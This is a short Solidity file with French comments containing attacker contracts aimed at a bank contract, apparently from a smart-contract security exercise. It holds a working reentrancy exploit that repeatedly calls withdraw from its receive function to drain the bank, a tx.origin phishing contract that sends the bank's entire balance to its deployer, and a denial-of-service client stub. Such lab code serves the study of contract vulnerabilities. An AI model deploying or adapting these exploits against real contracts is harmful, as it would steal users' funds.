// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
    function payFrom(address payable to, uint256 amount) external;
}

// Attaque 1 : Reentrancy
contract ReentrancyAttacker {
    IBank public immutable bank;
    uint256 public mise;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        mise = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= mise) {
            bank.withdraw();
        }
    }
}

// Attaque 3 : tx.origin
contract TxOriginAttacker {
    IBank public immutable bank;
    address payable public immutable attacker;

    constructor(IBank _bank) {
        bank = _bank;
        attacker = payable(msg.sender);
    }

    function claimReward() external {
        bank.payFrom(attacker, address(bank).balance);
    }
}

// Attaque 4 : Deni de service
contract DosClient {
    IBank public immutable bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function joinBank() external payable {
        bank.deposit{value: msg.value}();
    }
}
